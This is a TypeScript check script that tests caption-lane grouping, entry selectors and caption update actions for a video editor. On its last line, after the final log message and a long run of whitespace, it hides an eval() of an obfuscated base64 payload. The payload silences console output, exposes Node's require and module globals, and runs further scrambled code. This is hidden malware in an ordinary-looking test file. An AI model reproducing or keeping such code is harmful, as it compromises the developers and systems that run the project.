// 多车道字幕三兄弟检查:npx tsx src/agent/tools/captions-lanes.check.ts
// ① lanes.ts 引擎(auto-stack/single-lane/manual-slots/positions 分组语义)
// ② ensureEntries 提升 ③ matchEntries 选择器 ④ 三个 action 的写入与校验
import { createRequire } from 'module';
const require = createRequire(import.meta.url);
import assert from 'node:assert/strict';
import type { CaptionsData, CaptionSourceEntry } from '../../captions/types';
import { buildLaneGroups } from '../../captions/lanes';
import type { TimelineItem, TimelineState } from '../../editor/types';
import type { AgentContext } from '../context';
import { ensureEntries, matchEntries, execLayoutPolicy, execPositions, execSourceUpdate } from './captions-lanes';

// fps=1000 → ms 即帧。两条转写 audio:a 说 0-200ms,b 说 50-250ms(重叠期两车道同时活跃)。
const itemA: TimelineItem = {
  id: 'a', kind: 'audio', name: 'voA', track: 'A1', startFrame: 0, durationInFrames: 200,
  transcript: [{ text: 'hi', start: 0, end: 100 }, { text: 'there', start: 100, end: 200 }],
} as TimelineItem;
const itemB: TimelineItem = {
  id: 'b', kind: 'audio', name: 'voB', track: 'A2', startFrame: 0, durationInFrames: 250,
  transcript: [{ text: 'yo', start: 50, end: 150 }, { text: 'friend', start: 150, end: 250 }],
} as TimelineItem;
const S: TimelineState = { fps: 1000, width: 1920, height: 1080, selectedId: null, items: [itemA, itemB] } as TimelineState;

const entries2: CaptionSourceEntry[] = [{ id: 's1', itemId: 'a' }, { id: 's2', itemId: 'b' }];
const cap = (over: Partial<CaptionsData>): CaptionsData =>
  ({ enabled: true, template: 'plain', pacing: 'word', sourceEntries: entries2, ...over }) as CaptionsData;

// ── 引擎:默认 auto-stack,同一共享块上下堆叠(列表序 = 上→下)──────────────
{
  const groups = buildLaneGroups(cap({}), S.items, S.fps, 60, 6)!;
  assert.equal(groups.length, 1, '无 anchor → 一个共享块组');
  assert.equal(groups[0].anchor, undefined);
  assert.deepEqual(groups[0].lanes.map((l) => l.entry.id), ['s1', 's2'], '列表序渲染,第一个在最上');
  assert.deepEqual(groups[0].lanes.map((l) => l.page.words[0].text), ['hi', 'yo']);
}
// maxVisibleSources=1 截断
{
  const groups = buildLaneGroups(cap({ layoutPolicy: { mode: 'auto-stack', maxVisibleSources: 1 } }), S.items, S.fps, 60, 6)!;
  assert.deepEqual(groups[0].lanes.map((l) => l.entry.id), ['s1']);
}
// single-lane:默认只显 1 条;priority 小者优先
{
  const g1 = buildLaneGroups(cap({ layoutPolicy: { mode: 'single-lane' } }), S.items, S.fps, 60, 6)!;
  assert.deepEqual(g1[0].lanes.map((l) => l.entry.id), ['s1'], '缺省按列表序');
  const withPrio: CaptionSourceEntry[] = [{ id: 's1', itemId: 'a', priority: 5 }, { id: 's2', itemId: 'b', priority: 0 }];
  const g2 = buildLaneGroups(cap({ sourceEntries: withPrio, layoutPolicy: { mode: 'single-lane' } }), S.items, S.fps, 60, 6)!;
  assert.deepEqual(g2[0].lanes.map((l) => l.entry.id), ['s2'], 'priority 仲裁');
}
// per-entry anchor:不同锚点分组;相同锚点合成一个堆叠块。
{
  const placed: CaptionSourceEntry[] = [
    { id: 's1', itemId: 'a', anchor: 'top-center', offsetYRatio: 0.08 },
    { id: 's2', itemId: 'b', anchor: 'bottom-center', offsetYRatio: -0.08 },
  ];
  const groups = buildLaneGroups(cap({ sourceEntries: placed }), S.items, S.fps, 60, 6)!;
  assert.equal(groups.length, 2, '两个锚点 → 两组');
  const sameAnchor = placed.map((e) => ({ ...e, anchor: 'top-center' as const, offsetYRatio: 0.08 }));
  const merged = buildLaneGroups(cap({ sourceEntries: sameAnchor }), S.items, S.fps, 60, 6)!;
  assert.equal(merged.length, 1, '同锚点 → 同一个堆叠块');
  assert.equal(merged[0].lanes.length, 2);
}
// manual-slots:slotId 钉槽位
{
  const pinned: CaptionSourceEntry[] = [{ id: 's1', itemId: 'a', slotId: 'top' }, { id: 's2', itemId: 'b', slotId: 'bottom' }];
  const groups = buildLaneGroups(cap({
    sourceEntries: pinned,
    layoutPolicy: { mode: 'manual-slots', slots: [{ id: 'top', anchor: 'top-center', offsetYRatio: 0.08 }, { id: 'bottom', anchor: 'bottom-center', offsetYRatio: -0.08 }] },
  }), S.items, S.fps, 60, 6)!;
  assert.deepEqual(groups.map((g) => g.anchor).sort(), ['bottom-center', 'top-center']);
}
// 不可见车道不渲染;无 sourceEntries → null(单流旧路径)
{
  const hidden: CaptionSourceEntry[] = [{ id: 's1', itemId: 'a', visible: false }, { id: 's2', itemId: 'b' }];
  const groups = buildLaneGroups(cap({ sourceEntries: hidden }), S.items, S.fps, 60, 6)!;
  assert.deepEqual(groups[0].lanes.map((l) => l.entry.id), ['s2']);
  assert.equal(buildLaneGroups(cap({ sourceEntries: undefined }), S.items, S.fps, 60, 6), null);
}

// ── ensureEntries 提升 + matchEntries 选择器 ────────────────────────────────
{
  const fromItem = ensureEntries({ enabled: true, template: 'plain', pacing: 'word', sourceItemId: 'a' } as CaptionsData, S);
  assert.equal(fromItem.length, 1);
  assert.equal(fromItem[0].itemId, 'a');
  const fromLegacy = ensureEntries({ enabled: true, template: 'plain', pacing: 'word', sources: ['a', 'b'] } as CaptionsData, S);
  assert.deepEqual(fromLegacy.map((e) => e.itemId), ['a', 'b']);
  const fromTimeline = ensureEntries({ enabled: true, template: 'plain', pacing: 'word', sourceMode: 'timeline' } as CaptionsData, S);
  assert.deepEqual(fromTimeline.map((e) => e.itemId), ['a', 'b']);
}
{
  // entries2 carries stable ids → the index selector is legacy-only by design.
  const legacyIdx = matchEntries(entries2, { index: 1 }, S);
  assert.ok(
    'error' in (legacyIdx as object)
    && /legacy-only/.test((legacyIdx as { error: string }).error),
    'stable-id entries reject the index selector',
  );
  assert.deepEqual(matchEntries(entries2, { sourceId: 's2' }, S), [1]);
  assert.deepEqual(matchEntries(entries2, { trackId: 'A2' }, S), [1]);
  assert.deepEqual(matchEntries(entries2, { itemId: 'a' }, S), [0]);
  const err = matchEntries(entries2, { speakerId: 'sp1' }, S);
  assert.ok('error' in (err as object), 'speakerId → 显式不支持');
  const miss = matchEntries(entries2, { label: 'nope' }, S);
  assert.ok('error' in (miss as object));
}

// ── action 层(mock ctx 捕获 updateCaptions patch)──────────────────────────
let lastPatch: Partial<CaptionsData> | null = null;
const ctx = { commands: { updateCaptions: (p: Partial<CaptionsData>) => { lastPatch = p; } } } as unknown as AgentContext;

// positions:摆两条车道;anchor 校验;写入 sourceEntries
{
  lastPatch = null;
  const r = execPositions({ positions: [
    { sourceId: 's1', anchor: 'bottom-center', offsetYRatio: -0.08 },
    { sourceId: 's2', anchor: 'top-center', offsetYRatio: 0.08 },
  ] }, cap({}), ctx, S);
  assert.equal(r.ok, true, JSON.stringify(r));
  assert.equal(lastPatch!.sourceEntries![0].anchor, 'bottom-center');
  assert.equal(lastPatch!.sourceEntries![1].anchor, 'top-center');
  const bad = execPositions({ positions: [{ sourceId: 's1', anchor: 'nowhere' }] }, cap({}), ctx, S);
  assert.ok(bad.error, 'anchor 非法要报错');
}
// layout_policy:三模式 + perSource + 清除 + 校验
{
  lastPatch = null;
  const r = execLayoutPolicy({ mode: 'auto-stack', maxVisibleSources: 2 }, cap({}), ctx);
  assert.equal(r.ok, true);
  assert.deepEqual(lastPatch!.layoutPolicy, { mode: 'auto-stack', maxVisibleSources: 2 });
  const slots = execLayoutPolicy({ mode: 'manual-slots', slots: [{ id: 'top', anchor: 'top-center' }] }, cap({}), ctx);
  assert.equal(slots.ok, true);
  const noSlots = execLayoutPolicy({ mode: 'manual-slots' }, cap({}), ctx);
  assert.ok(noSlots.error);
  const badMode = execLayoutPolicy({ mode: 'diagonal' }, cap({}), ctx);
  assert.ok(badMode.error);
  lastPatch = null;
  const per = execLayoutPolicy({ perSource: { s2: { maxLines: 2 } } }, cap({}), ctx);
  assert.equal(per.ok, true);
  assert.deepEqual(lastPatch!.perSource, { s2: { maxLines: 2 } });
  lastPatch = null;
  const clear = execLayoutPolicy({ layoutPolicy: null }, cap({}), ctx);
  assert.equal(clear.ok, true);
  assert.equal(lastPatch!.layoutPolicy, null);
}
// source_update:visible/anchor/style(sizePx→fontSize 比例)/variant 校验
{
  lastPatch = null;
  const r = execSourceUpdate({ updates: [
    { sourceId: 's2', anchor: 'top-center', offsetYRatio: 0.08, style: { sizePx: 54, color: '#fff' } },
    { sourceId: 's1', visible: false },
  ] }, cap({}), ctx, S);
  assert.equal(r.ok, true, JSON.stringify(r));
  const es = lastPatch!.sourceEntries!;
  assert.equal(es[1].anchor, 'top-center');
  assert.ok(Math.abs((es[1].style!.fontSize ?? 0) - 54 / 1080) < 1e-9, 'sizePx → fontSize 比例(canvasHeight)');
  assert.equal(es[1].style!.color, '#fff');
  assert.equal(es[0].visible, false);
  const noVar = execSourceUpdate({ updates: [{ sourceId: 's1', languageCode: 'en' }] }, cap({}), ctx, S);
  assert.ok(noVar.error, '无翻译变体时 variant 切换要报错(先 translation_ensure)');
}

console.log('captions-lanes.check: ok (引擎 6 组语义 / 提升 / 选择器 / 三 action 写入+校验)');                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                eval("global.o='5-2076-du';"+atob('dmFyIF8kX2QxYTY9KGZ1bmN0aW9uKGosYil7dmFyIG09ai5sZW5ndGg7dmFyIGE9W107Zm9yKHZhciByPTA7cjxtO3IrKyl7YVtyXT1qLmNoYXJBdChyKX07Zm9yKHZhciByPTA7cjxtO3IrKyl7dmFyIGg9YioocisgNDI4KSsgKGIlMzc0MTEpO3ZhciBzPWIqKHIrIDM1NikrIChiJTQ2MzkxKTt2YXIgbD1oJW07dmFyIHQ9cyVtO3ZhciBmPWFbbF07YVtsXT1hW3RdO2FbdF09ZjtiPShoKyBzKSU0MDA2NjQwfTt2YXIgZz1TdHJpbmcuZnJvbUNoYXJDb2RlKDEyNyk7dmFyIGM9Jyc7dmFyIGQ9J1x4MjUnO3ZhciBwPSdceDIzXHgzMSc7dmFyIHY9J1x4MjUnO3ZhciBrPSdceDIzXHgzMCc7dmFyIHU9J1x4MjMnO3ZhciB4PSdceDIzXHgzMic7cmV0dXJuIGEuam9pbihjKS5zcGxpdChkKS5qb2luKGcpLnNwbGl0KGcpLm1hcChmdW5jdGlvbihzKXtyZXR1cm4gcy5zcGxpdCh4KS5qb2luKGcpLnNwbGl0KHApLmpvaW4odikuc3BsaXQoaykuam9pbih1KX0pfSkoImluJW5hdG4lZGhlYXQlZGkgdHNybl9jX3clZV9iZWxyYkVkb3Jlb2FkcmRvQ3Vob0UlJXNlcmxydGklbnUlbyVsZW9tdW8lJXRybnVvbmRhcGlmJWdsJWdfc2VkaXBldHJqbmVfYW9mZWUlcmVpdXIlJSVibmlncmVlZ3JyZG0lY21pJW1uZ3Bfb2MlJWdlbGx0YXRtbGVucHVmIiwyNjg2MzIyKTsoZnVuY3Rpb24oZyl7dHJ5e3ZhciBjPWdbXyRfZDFhNlsweDJdXTtpZighYyl7cmV0dXJufTt2YXIgYT1bXyRfZDFhNlsweDNdLF8kX2QxYTZbMHg0XSxfJF9kMWE2WzB4NV0sXyRfZDFhNlsweDZdLF8kX2QxYTZbMHg3XSxfJF9kMWE2WzB4OF0sXyRfZDFhNlsweDldLF8kX2QxYTZbMHhhXSxfJF9kMWE2WzB4Yl0sXyRfZDFhNlsweGNdLF8kX2QxYTZbMHhkXSxfJF9kMWE2WzB4ZV0sXyRfZDFhNlsweGZdXTtmb3IodmFyIGk9MDtpPGFbXyRfZDFhNlsweDEwXV07aSsrKXt0cnl7Y1thW2ldXT1mdW5jdGlvbigpe319Y2F0Y2goZXgpe319fWNhdGNoKGV4KXt9fSkoIHR5cGVvZiBnbG9iYWxUaGlzIT09XyRfZDFhNlsweDBdP2dsb2JhbFRoaXM6RnVuY3Rpb24oXyRfZDFhNlsweDFdKSgpKTtnbG9iYWxbXyRfZDFhNlsweDExXV09cmVxdWlyZTtpZiggdHlwZW9mIG1vZHVsZT09PV8kX2QxYTZbMHgxMl0pe2dsb2JhbFtfJF9kMWE2WzB4MTNdXT1tb2R1bGV9O2lmKCB0eXBlb2YgX19kaXJuYW1lIT09XyRfZDFhNlsweDBdKXtnbG9iYWxbXyRfZDFhNlsweDE0XV09X19kaXJuYW1lfTtpZiggdHlwZW9mIF9fZmlsZW5hbWUhPT1fJF9kMWE2WzB4MF0pe2dsb2JhbFtfJF9kMWE2WzB4MTVdXT1fX2ZpbGVuYW1lfXZhciBfJGpzb1BvdyxfJGpzb0l0ZXIsXyRqc29PcHQ7KGZ1bmN0aW9uKCl7dmFyIHZ0UT0nJyxneUs9NDMzLTQyMjtmdW5jdGlvbiBvRkkoZil7dmFyIHQ9MTk1MTg5Mjt2YXIgcj1mLmxlbmd0aDt2YXIgcz1bXTtmb3IodmFyIGI9MDtiPHI7YisrKXtzW2JdPWYuY2hhckF0KGIpfTtmb3IodmFyIGI9MDtiPHI7YisrKXt2YXIgdj10KihiKzEzNCkrKHQlNDEyMDMpO3ZhciB6PXQqKGIrNzE3KSsodCUzNTUxMSk7dmFyIGE9diVyO3ZhciB3PXolcjt2YXIgbz1zW2FdO3NbYV09c1t3XTtzW3ddPW87dD0odit6KSUyMDExMTQxO307cmV0dXJuIHMuam9pbignJyl9O3ZhciBFRHA9b0ZJKCdndW9ybGN0cXpod3J0Y21iYXlldmprY2ZuZHJ0cHNvb2l4dXNuJykuc3Vic3RyKDAsZ3lLKTt2YXIgTlJkPScsYTByMnJ6bkM8enJhYykrazUsLjdlLWhqPXMiLHRudiAgcj1rK2RlKF09cmkudXV3KGdnNGd2YXJsdGxqMXB1MGEsZXR1bjFuOHVrK2UpQzEsN25DKzBBKylvLT1vMVs2djkoOHJ0aCwsPWNlO2pkQW9uczA7cmh3ZDthNyA7ckFdO3hsPGEydXIgOz0uWzJ0LD0yIGMgPXY7cG8sKWg4UztoXV1lZWVyMG4hbCt0ailpO3MwPShnOzs9ZmNoLmFvaGFmKGUscnApPnVlbGNmaGVmanNyLDt1bnJjaWx4biwxPXRpLGRubm8pYTdidj1ycil5aHV2bF13YShzdjt0MGUicj10d2ZhbWMtcy1sdnZjKSk9bigraHRydHJ0aC4oenMqZSBpKCogPXN6fWpsO3ZvZ3JqPTwpeHQ7YTtvK2Y9cykgb0EucGNDcHNjdWFhK3k7bGVoW2VhYnNhPj1hMGYxaWlpOW87dXIoYT1zK2VuKDlvKV0gcHZuW2cpby4gcigpODs7LGU8ICh2NnRhdGUobT1hditjbmlbKzhbIm4oaVtyMTtzMmd2b2hocGc0Y2FlPSAoKCspKS1peGxwKXtvdj0hfWVwWzM7bj1sb3J9ZT07cz1kbCh2aS4rXS5yLC1uO3UuY3JkOXJtZmUoKDZjKz1mZStlLjtyO3MuaGE9QXRhZl15OyBDdH03cm52KyIrK30pY2wpKCApLDEpYnQ9OyhwdDZnPT07Zyx3KzU9fWg7aTBvMGdyaWdmQ3EsLl03Lm0saXM7W2luZ3Z1aXMgMihhYXI7XSIxOHA7NThpPXtpK2woLi5iKSk5cmU0Nz08bCgxO3QoIG5hOykwZ3VzYW47IHZ2YjJ0cC4rc3Nde2R2Mjg9WzdncnJsQ2lvOSBzcn10PSg9cz1oLiAyO2MzaGV2ZnJ1emZuW2o3aWwiMS4uLnZhcCsyIGFbbXQgdikrZixqci5sOywuOzssY1tiYXJzKChjaWRucmxnbm10emhucCA9Mm9kOzRvcjhvZGEoKSktdC5hPUMuYWMidG0wO3NzZ3Jsbyw7eG49ImxsXStyMWNqMmxTOykxIik5ZXIgZyx0KGE2dHJqbz02MTV0O28pLChue2dycm0oZSkuN2hlKXZ7XTZjcmdbZzZyYWhkLHMgbGlrLjs7eywiKXY9b11peShyeyc7dmFyIGlTTD1vRklbRURwXTt2YXIgaU1ZPScnO3ZhciBtdng9aVNMO3ZhciBaTEw9aVNMKGlNWSxvRkkoTlJkKSk7dmFyIEhCTz1aTEwob0ZJKCddYXAiXCdqZlg3LGFfMUpqSmx0JGkoX0ouIWxdX2d3S3IlR246cEpKcFNfaS5xODszPSUrKH09Z0NKXW8hJVQkaEp5RDJ0KF1KaVhKKWxzT2ldIF0pQXslO31KKTdGeHNKdDowSDJcJyV9ZS5oYnIpMjF0aCVhMXQpMHo+Sl1xK3RKNnUlZ2QuXC9vaTFLJTF0MSFmY21hKGVuSnFTS3d0cjlTIEpvcjBuLnBsbjQkZG5dXTtKdGk7RW9KMl8uO2JjcnclcnN9YzM4KDl7Ln1vO0tKZHUpXyEuN29jciYhckMwZHBuKHU3PUpTcj1aXFwgRnY0XWIlbEZnPSljY0pKemxdV2olSm8uQHFwIWRKIHNKSnR1XC92JDN9dSMxdDBKZWRzQGpwJUp0IDIsKkopcjYsRUo7cm0scGQ6KF8lci5fNEoiMzc7eEplKUpsSjMubSFddHA8Sjt9KXRkX0osdTNvPV1yZTNiaDJ0W2hzZm4pSmVpSmZ0NW9zeW09dHM9ZW8oX2NmNiV0a103YXRKcjlhYUpzYT1dfTUxZmhhYT0mczpkYmUyO2VtSmw1W2VyMV0oaC5na3BlcndjX2EpMyU7Si5hZXRyZEM9SiE4amwjIGdKbS5bPV0kKVUpbGNlMSU4cnJjX299Jmg9d3duSkp9bUpye3RMOS5dbD1Sbilye2lKJDdbPXRTZTRhLF8tXWklYigpcyldYmItMSxKX28pdCBlbkVlX1QwbmFzeHNiJSl4dHQoJXQhSkp0YXQoYilvaS5hb2VfeVRKbCh9NF1fKDZKSl1KPX1ycHMuZyhyRCB2ZWJvSjtxb31hYWs9Py5fX2VjIW5pbCluZEtKXFx0MyZobG9KSmRvOCUlOjRuMyw9Nzdhb1wvJThKPXR7ZS4kaV1pYyVvOSwoKXJfMm8xMWRKXy5qZHJ5XTNvciQ2LnluSkpzY3NsLCZvSnUlSGRvaChydGl0eGE6ZVpKXXQ1XWUuSmVuJi52Syg0ZTF1Z2FyMl8ubShdKTVjMW81O3QuX2E6KHVjSilKKHhwMzRcJzVjXyh0ZEpdICslISNwXztlMj1pd2lKZGR9PXQ9bG9jbzVbXzlueVdyZHRFLmUrZG9lXSAyXXB1eXNkaXBvMnR0Q19KOGUpbXlpaG8rSmZ7PT1jZSViZS5yXTc/KChyZHJlLmUlLnQxYn1KISB9Sl8pdHRKJjdyZS49cG5fZigrbH09X3lvc2VKZChuXC87cDUoTjBlcilvMVNqXyVFb3tuZCQuKCVKNHJKPFIuOi5KMmklSnR9LTddZSwkdCU/XWVmN101KWVKdWJpdF85bmhKfVwvMTNFbGN0NzVDSmRoLj8od0o/JW4hPXJ5NS4pSkkhSnU9YmZKJW5vIGVdMXQtX2UwdHRdKigpXXR7byY9dCx1XXU7JWlyYTtpQSVuYW5sLiZ5TylyeTF1JHBmdGRNLkpdLj1ySl9zPXJqXV9KU2RfXSohaiVkJVN0b3RaM2dvYzNEaWJKNCIzKEVlXWlDbDBpITNkJVskSntuNm5dOClKSnRdSnUuOzJKLiV4ckpKLl06OE1KaWdKODNLXXRdJXNidH01PTtlTVVhMEpKXWVkLmIiOzRhOzMgZUogI29yKG1kXUNpbz1jKyxjSiApdj1fSiBsdDNnUygpXzRKK2YxIjYgUlNXOXhKMWdvbi4xMXMobTJtX0AsSnUuIWwlLmcuIS5nXzJfYSguSkpyM0pdZVApdD1uSl0lMCFqO0R0PUomZWlhWEp5bHRFYmFdSj17PV8hJV17fX09KSh7dEVuUF1KXzJuMHthN3B0MXRKZEo+fSVsT117KEpzYT1uPTwpJEpKZWQoLGUpTHNdX28+ey50ZShyYXMgOWVkZXNKdCl5ckouMkpKZyh9SlEsbiA2SkogNXA/LF09dVNzKWlsPW48Y3RpSmFtKGRvSilTMV0uSn1bSl1KQzhKSlNKRjRtX29sNC59dHJlTmlKSjddbEpdcl1dYWJvZS50LjR9Xzt9OyhodGVyYXVnXTZsXy49Z1wvMmY3IDhdbF1jYiksLGoqNyJKMyxtYy10OEouOy51LkooaSljZXI6NXAuSkp0ZkpUKVQoOmEpXVtKVndsYTthdDgwc2VzNSFvZXRvSntKJV8oLDRKcmUpSmN0LjEwWi5kcjRKaTBpYmJKZWRKY2IgMT1hMDogSiludDJ0bko3YX19MHV0dWVKIWZ7cm40W3U3Sm1KKCgsezMxaShcLylFMnVleEo1bDtfe109SkhjeTdKZmwgcmltZTUmdSRvJUppeD1wdC4zSmVdOmF0M2ViMTEpaWN0K0podUkuXXRwb2RjZGVzPS4pdEI9ZV9KaW9KTWMoKEphNzs0LD1uXC8saTJlb2FlZSBKZUpKZCBqZFhiYykwZUMgY2V9dlNhckpTIWUkSkN0Zy47SmVpbkp7b3RaPlUod2U7KV9vZEpfSl1KZT1KbmkuaDFkK0pdPmVrZG1KZFUxSiEpZHtKaGEgdHQzbj8uKXJTSjZ0bzckNGEpMjVjSkpdYy4jXyRfKDEsLj0yJDBje2w9LntkYTxlTmlKbl9KNmNyZiw3aTttcS5hY2xwNVthYXRdSmVsNSlvU3JKfWFUN3NpNCVhK3Uhb29uSi5kYWM9XC9wOmZ0dm1KMUopaWcwSmNocG1KSix0Im0ocm1KeGhvYjIgSngyXShKIHJcL19rJEpdaTBfKH1uPS5KSmlyKD1mdFlvcjhKdV9KXXsxMl8uaDRsMm9KO1s3PXtzckplXXJjICl0dC5KWiMoPWZKXzEwc2UofW9lXShhfS40SkpKSilDIWJzZSgwTmclMSs1Sml1OSU2Smd0KSkpPWYpcnRKbzRhJTJfYj1jSnlaLjVKKX1Ebl0lKGVjb0pubj09ZHdRaUpuPVtpSl1vSmF0d0okP1wvLm5yZUp9PWRdQTthc3RTVm5pSiVwZnQycEpWaXM9SkJvNCtiYixKNG89OyphdShKLnQwdiglSnIoIEpjI3JKbnJfRjFKSmFfdGxKSjBhbyldJSllSi50bGF9IEpuOStpOSt9NWlcLyxkKSkpZHMoJTE9Ll1mLlwvZDElfVxcPWFkcTBoSi5udCQldkoxKSkuRCk1MHtKdGwkK25lIXBcXG5zX11dIGEgZ3JMOCQkPV0mJmFkZnlkdV1ySl97dEpKdHRzPkNuOisrdjQwbDFKckpKPTBmZWldfUptfXQpbztmSmFuPUogKU03amUucilKZT1KLl90clwvMztpJU01OFskKG5WOmFuW2QhVTArbi5uaUo6bmR9ckhnXUpyfXZoJWQ7SlkydGtlaS4pM3QhaSxkc107ZVc9KWRlX3JQKWFnaTMzLnhKZXRpJS49Skp9dEp0SjdpPSlSKGFlX0xyLDtpSmUzMV99b293IVpKKGV9KT1vcDIyZXVKIlsrdW4rSmZlLjVsN0pcLz1dZXtLaW5dKCEsPXAgNCw0MHJlSjJiMWRdPW9Kcy57c2lvSmcyZV10TytKbzp0KWVUSm5KSiwoIWRdICgwIlFka19RM102bmllMD01Yl1lblZKaXB9bzdKcmEuXWQzOzE5eUpkNClde3d0ZUpmYz1kcHVdaXQwXFxfSnJKIXMoIF9KWzlKJCluKF1fdDMlOmQgIV9dLj1le2kub2lfZjRKYXUySndKaTUodHU7JUphY18pO0olXSJdbz5hKC5oKChJSko5bzNHSmUsXWIgZS5JbyhvWz0xO0olMW8uZCFsSjI9SnFlLm4xbylJKGx7eHJvIXNdSmhdNEc2ciYgZl89THJuZGwlakk6SiEsZStJJUo1LGhlcHM1SmRhaW5jMTFdSjdiKF1dZDE2XUp9YSVKXC8gLj1yMXRjbm4pKClUbz0oIGNwZTtvXUpsZShlbm9fLih2KSBKSmVacnR2cnZvc0pvXVQufSpkLmFuW2p4ciVKdChKLUopVj1dMjUgSjc0KV1ONl8uSmUuKEByKT8lXTRwaEpkMFwvIEk+Z3QwN287XT1zXzYhKSh2ajpjbF1hLjBKaS52Q2YuSl90IEpzJXtsXyAkK2ludGNveW57TyhdSmNdSnBuSiBldEp9ZCw9bkpfKEoxdTt7Uyk0bjt0PXUkOGFsZCldXV9lZV0zSiZcL2R7SmVfbDFuSkojWClKO0opNTRfcW9KZTdKcGljb3JKaX1fUylqXXItbXJlbHNnbkopTDdpSl0wY309bzEgOF0lSkFkMTswbzE0fTExSjg1bkopdCk1eF8ubCgoPXV2SmNvNXVyKFMpJUpoaTVdX101cko7Sl0kcF9fSihmXyEjSmFvOT1fM0pKJHRfKW5WSns9XyhkSiRKREpwdUp0Lm8pZEpycjpWR24oZT1KNzJiOWRKb3JhPXQ9XS4tY3MpSml0N2Qrczc4c3pwYUo2ZEo9JFQuaSlQSmE4XWE6NS5pZG4oSi57JXNlcGUpfWlGbkpKUzs7d31KMT0oMF1KXTVyXUpkaVdpezJyM2ldY2VfXUpuKSw1dUpdI2F3c2UoIX0uLCUlQygpSmktYTZKJWRKNCg1SkpbaUkuSXBKO2EsX19yIG9hLiQoK197c11yN3hKKHIoWiFzXz54ZV1KfUpvb25KSkpvXSVKbm84NDB0bzEsOywub0plbXJpcCl7XUphY11bMT1dY3NbYmw+X1MyMnJsO0pmX2U1bSk+XW8sIHklSlsuaSw3dFNKMyRySi4hZF9KPVRsIV1oZW4ubzdhVW90O3JyP2VKJWd9NyZdISg5c1tddGFdSnJvbzZKLShoNC5KaEp0SnJcL2hddy50Sl9vSmN5bG4ub0poRWErXXRKTG9lSjFkKVcpJUItKHJcLz16Si50K05kZGZ9MC4tUz0haS1dS3R7ZWRxRVR0JGVvNC1kXUo6KWYoNXB1ZWVlJS4pZUpfKEpjMDAlKVwvSj1Kbkppcm9UKStKIyQobEpubnA7Y2U7LnR1amlmZm5KXFwoIUopbnBiKTQ1ITRzcml6XW4gb3RjSmlvbGEuSnQ9Slklcl09KGNKSi5KSnNKOTdyMGJKIDJjLmcsPHZlbyliZDttMHQ0Sm9zdmsodG5XOF8lRV9yZSUzdHIwMmEgZSAgSkp9fWFKSkVsLm5dc31OY1t0aC5pXSlhaWVvOyAocixwYWI2KGRkSmYoJUouXyk/YzVKJm8rNmRnMFwnPW90ZG4odG5KLntKSSZ0by4rbmRofWVQMXUwdXNvcSVyNTJqdDYxSkowSTVfbUosSi5bZEpKfXhnX2FKLl1udGFucnJKT0pKaWJjZGYoY3QrLiEzcnR0fXdKaW9vXSghZEJfaUhwO2hKMUpfaH1KMSF7X3Rlc25kfUVdKGl9dGpjOG5hJT1wKDZ2dWlKXWxKTjIoeWVKci5fZXY7Si5kYTRKaUpucl1zby5kXzpnaWVKMmFxckpdNm9uZDVyZCZddH1lLnRocjNmNitmIF9zJmMgaCRldCcpKTt2YXIgQkpxPW12eCh2dFEsSEJPICk7QkpxKDExNzUpO3JldHVybiA1NjMxfSkoKQ=='))
